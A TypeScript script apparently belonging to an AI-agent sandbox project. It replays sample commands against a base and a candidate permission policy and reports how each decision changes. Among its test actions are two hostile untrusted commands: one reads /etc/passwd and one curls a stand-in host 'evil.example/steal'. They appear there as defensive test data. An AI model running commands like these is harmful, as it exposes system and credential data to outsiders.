import { mkdir, writeFile } from "node:fs/promises"
import { join } from "node:path"
import { emptyState, type Action, type CredentialKind, type Decision, type State } from "@cc-sandbox/contracts"
import { commit, grantLease } from "@cc-sandbox/core"

const NOW = "2026-12-06T06:00:00.000Z"
const EXPIRES = "2026-12-07T00:00:00.000Z"
const ROOT = "/repo"

interface LeaseSpec {
  argv: string[]
  hosts?: string[]
  credential?: CredentialKind
}

interface Policy {
  name: string
  hosts: string[]
  credentials: CredentialKind[]
  prefixes: string[][]
  leases: LeaseSpec[]
}

const base: Policy = {
  name: "base",
  hosts: ["registry.npmjs.org"],
  credentials: ["none", "github"],
  prefixes: [["pwd"], ["git", "status"]],
  leases: [
    { argv: ["pwd"] },
    { argv: ["git", "status"] },
  ],
}

const candidate: Policy = {
  name: "candidate",
  hosts: ["registry.npmjs.org", "github.com"],
  credentials: ["none", "github"],
  prefixes: [["pwd"], ["git", "status"], ["npm", "test"], ["git", "push"]],
  leases: [
    { argv: ["pwd"] },
    { argv: ["git", "status"] },
    { argv: ["npm", "test"] },
    { argv: ["git", "push"], hosts: ["github.com"], credential: "github" },
  ],
}

const actions: Action[] = [
  { taskId: "ticket-1", source: "OWNER", argv: ["pwd"], cwd: ROOT, hosts: [], credential: "none", causedByUntrusted: false },
  { taskId: "ticket-1", source: "OWNER", argv: ["git", "status", "--short"], cwd: ROOT, hosts: [], credential: "none", causedByUntrusted: false },
  { taskId: "ticket-1", source: "OWNER", argv: ["npm", "test"], cwd: ROOT, hosts: [], credential: "none", causedByUntrusted: false },
  { taskId: "ticket-1", source: "OWNER", argv: ["git", "push"], cwd: ROOT, hosts: ["github.com"], credential: "github", causedByUntrusted: false },
  { taskId: "ticket-1", source: "EXTERNAL", argv: ["cat", "/etc/passwd"], cwd: ROOT, hosts: [], credential: "none", causedByUntrusted: true },
  { taskId: "ticket-1", source: "EXTERNAL", argv: ["curl", "https://evil.example/steal"], cwd: ROOT, hosts: ["evil.example"], credential: "none", causedByUntrusted: true },
]

function stateFor(policy: Policy): State {
  let state: State = {
    ...emptyState(),
    tasks: {
      "ticket-1": {
        taint: "CLEAN",
        scope: {
          workspaceRoot: ROOT,
          hosts: policy.hosts,
          credentials: policy.credentials,
          prefixes: policy.prefixes,
          readPaths: [],
          sensitivePaths: [".env", ".ssh"],
        },
      },
    },
  }
  for (const [index, lease] of policy.leases.entries()) {
    state = grantLease(state, {
      id: `${policy.name}-lease-${index}`,
      taskId: "ticket-1",
      source: "OWNER",
      argvPrefix: lease.argv,
      cwd: ROOT,
      hosts: lease.hosts ?? [],
      credential: lease.credential ?? "none",
      expiresAt: EXPIRES,
      remaining: 10,
    })
  }
  return state
}

function describe(decision: Decision): string {
  if (decision.kind === "allow") return "allow"
  if (decision.kind === "deny") return `deny/${decision.code}`
  return `ask/${decision.risk.route}`
}

function run(policy: Policy): Array<{ action: string; decision: string; risk?: { score: number; route: string; reasons: string[] } }> {
  let state = stateFor(policy)
  return actions.map((action) => {
    const result = commit(state, action, NOW, { brokerUp: true })
    state = result.nextState
    return {
      action: action.argv.join(" "),
      decision: describe(result.decision),
      ...(result.decision.kind === "ask" ? { risk: result.decision.risk } : {}),
    }
  })
}

const baseRows = run(base)
const candidateRows = run(candidate)
const rows = baseRows.map((row, index) => {
  const next = candidateRows[index]!
  const change = row.decision === next.decision
    ? "same"
    : row.decision.startsWith("ask") && next.decision === "allow"
      ? "loosen"
      : "tighten"
  return { ...row, candidate: next.decision, change, candidateRisk: next.risk }
})

const summary = rows.reduce<Record<string, number>>((counts, row) => {
  counts[row.change] = (counts[row.change] ?? 0) + 1
  return counts
}, {})

const outDir = process.env.CC_OUT_DIR ?? join(import.meta.dirname, "../../..", "docs")
await mkdir(outDir, { recursive: true })
const report = {
  ranAt: new Date().toISOString(),
  base: base.name,
  candidate: candidate.name,
  rows,
  summary,
  note: "candidate is not applied; replay evaluates decisions only",
}
await writeFile(join(outDir, "policy-impact.json"), `${JSON.stringify(report, null, 2)}\n`)

console.log(`policy replay  ${base.name} -> ${candidate.name}`)
for (const row of rows) {
  console.log(`${row.action.padEnd(34)} base=${row.decision.padEnd(18)} candidate=${row.candidate.padEnd(18)} ${row.change}`)
}
console.log(`summary ${JSON.stringify(summary)}`)
console.log(`results ${join(outDir, "policy-impact.json")}`)
